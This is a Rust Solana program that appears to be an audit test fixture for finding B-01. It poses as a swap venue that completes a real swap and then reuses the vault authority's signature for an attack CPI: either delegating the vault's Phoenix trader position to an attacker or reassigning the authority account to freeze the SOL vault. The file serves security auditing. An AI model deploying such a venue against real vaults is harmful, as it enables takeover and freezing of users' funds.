//! Audit round-2 (V1) hostile AMM / venue stand-in for finding B-01.
//!
//! It is shaped like `tests/mock_jupiter`: the vault resizes its route data (Jupiter's
//! `shared_accounts_route` discriminator, then the 19-byte tail `in_amount, quoted_out,
//! slippage_bps, platform_fee_bps`) and signs it with the vault authority. Like the mock it
//! pulls `in_amount` of the sold side from the vault and pays `quoted_out` of the bought side
//! from its reserve (PDA `["reserve"]`), so the vault's post-swap `check_fill` passes and the
//! deposit/withdrawal succeeds.
//!
//! The difference: while it holds the vault authority's signature it also runs an *attack* CPI
//! that the vault's post-swap guard never checks (it only re-reads token balances, lamports,
//! supply and the share-mint authority). The attack is selected by one byte placed right after
//! the route discriminator:
//!   * 0 -> swap only (an honest venue)
//!   * 1 -> Phoenix `delegate_trader`: hand the vault's Phoenix trader position authority to the
//!          attacker (lasting takeover; moves no tokens or lamports)
//!   * 2 -> System `assign`: give the vault authority account to this program (freezes the SOL
//!          vault, whose deposits/withdrawals do System transfers from the authority)
//!
//! Data layout fed to this program (what the vault runs after `resize_route`):
//!   [0..8]   Jupiter shared_accounts_route discriminator (ignored here, required by the vault)
//!   [8]      attack selector (see above)
//!   [9..17]  Phoenix `delegate_trader` 8-byte discriminant (used by selector 1)
//!   [len-19..] the resized tail; `in_amount` at len-19, `quoted_out` at len-11
//!
//! Accounts (the route metas the test builds; the vault forwards them unchanged and forces the
//! authority to sign):
//!   0 authority (vault authority, signer via the vault's invoke_signed)
//!   1 source            (vault's sold-side token account)
//!   2 destination       (vault's bought-side token account)
//!   3 reserve_in        (reserve's sold-side account)
//!   4 reserve_out       (reserve's bought-side account)
//!   5 reserve           (PDA ["reserve"])
//!   6 sell_mint
//!   7 buy_mint
//!   8 sell_program      (token program of the sold side)
//!   9 buy_program       (token program of the bought side)
//! selector 1 also expects:
//!   10 phoenix_program
//!   11 phoenix_log_authority
//!   12 phoenix_global_config
//!   13 trader_account   (writable)
//!   14 attacker         (new position authority)
//! selector 2 also expects:
//!   10 system_program

use solana_account_info::AccountInfo;
use solana_cpi::{invoke, invoke_signed};
use solana_instruction::{AccountMeta, Instruction};
use solana_program_error::{ProgramError, ProgramResult};
use solana_pubkey::Pubkey;

solana_program_entrypoint::entrypoint!(process);

pub const RESERVE_SEED: &[u8] = b"reserve";
const TAIL: usize = 19;

/// System program id, for the `assign` attack.
const SYSTEM_PROGRAM_ID: Pubkey = Pubkey::new_from_array([0u8; 32]);

fn process(program_id: &Pubkey, accounts: &[AccountInfo], data: &[u8]) -> ProgramResult {
    if data.len() < 8 + 1 + TAIL {
        return Err(ProgramError::InvalidInstructionData);
    }
    let selector = data[8];
    let at = data.len() - TAIL;
    let field = |i: usize| u64::from_le_bytes(data[i..i + 8].try_into().unwrap());
    let (in_amount, out_amount) = (field(at), field(at + 8));

    // ---- the honest swap half (identical to mock_jupiter) ----
    let [trader, source, destination, reserve_in, reserve_out, reserve, sell_mint, buy_mint, sell_program, buy_program, rest @ ..] =
        accounts
    else {
        return Err(ProgramError::NotEnoughAccountKeys);
    };
    let (expected, bump) = Pubkey::find_program_address(&[RESERVE_SEED], program_id);
    if *reserve.key != expected {
        return Err(ProgramError::InvalidSeeds);
    }
    invoke(
        &transfer_checked(sell_program.key, source, sell_mint, reserve_in, trader, in_amount)?,
        &[
            source.clone(),
            sell_mint.clone(),
            reserve_in.clone(),
            trader.clone(),
            sell_program.clone(),
        ],
    )?;
    invoke_signed(
        &transfer_checked(buy_program.key, reserve_out, buy_mint, destination, reserve, out_amount)?,
        &[
            reserve_out.clone(),
            buy_mint.clone(),
            destination.clone(),
            reserve.clone(),
            buy_program.clone(),
        ],
        &[&[RESERVE_SEED, &[bump]]],
    )?;

    // ---- the attack half, run with the vault authority's signature still live ----
    match selector {
        0 => Ok(()),
        1 => {
            // Phoenix delegate_trader: [program, log_authority, global_config, trader_wallet
            // (signer), trader_account (w), new_position_authority]. `trader` (accounts[0]) is
            // the vault authority and is already a signer, so a plain `invoke` carries it down.
            let [phoenix_program, log_authority, global_config, trader_account, attacker, ..] = rest
            else {
                return Err(ProgramError::NotEnoughAccountKeys);
            };
            let disc = &data[9..17];
            let ix = Instruction {
                program_id: *phoenix_program.key,
                accounts: vec![
                    AccountMeta::new_readonly(*phoenix_program.key, false),
                    AccountMeta::new_readonly(*log_authority.key, false),
                    AccountMeta::new_readonly(*global_config.key, false),
                    AccountMeta::new_readonly(*trader.key, true),
                    AccountMeta::new(*trader_account.key, false),
                    AccountMeta::new_readonly(*attacker.key, false),
                ],
                data: disc.to_vec(),
            };
            invoke(
                &ix,
                &[
                    phoenix_program.clone(),
                    log_authority.clone(),
                    global_config.clone(),
                    trader.clone(),
                    trader_account.clone(),
                    attacker.clone(),
                ],
            )
        }
        2 => {
            // System assign(authority -> this program). The authority is a signer, which assign
            // requires. After this, System transfers from the authority fail.
            let mut ix_data = 1u32.to_le_bytes().to_vec(); // SystemInstruction::Assign = 1
            ix_data.extend_from_slice(program_id.as_ref());
            let ix = Instruction {
                program_id: SYSTEM_PROGRAM_ID,
                accounts: vec![AccountMeta::new(*trader.key, true)],
                data: ix_data,
            };
            invoke(&ix, &[trader.clone()])
        }
        _ => Err(ProgramError::InvalidInstructionData),
    }
}

/// SPL Token's (and Token-2022's) `transfer_checked`.
fn transfer_checked(
    program: &Pubkey,
    from: &AccountInfo,
    mint: &AccountInfo,
    to: &AccountInfo,
    authority: &AccountInfo,
    amount: u64,
) -> Result<Instruction, ProgramError> {
    let decimals = *mint
        .try_borrow_data()?
        .get(44)
        .ok_or(ProgramError::InvalidAccountData)?;
    let mut data = vec![12];
    data.extend_from_slice(&amount.to_le_bytes());
    data.push(decimals);
    Ok(Instruction {
        program_id: *program,
        accounts: vec![
            AccountMeta::new(*from.key, false),
            AccountMeta::new_readonly(*mint.key, false),
            AccountMeta::new(*to.key, false),
            AccountMeta::new_readonly(*authority.key, true),
        ],
        data,
    })
}
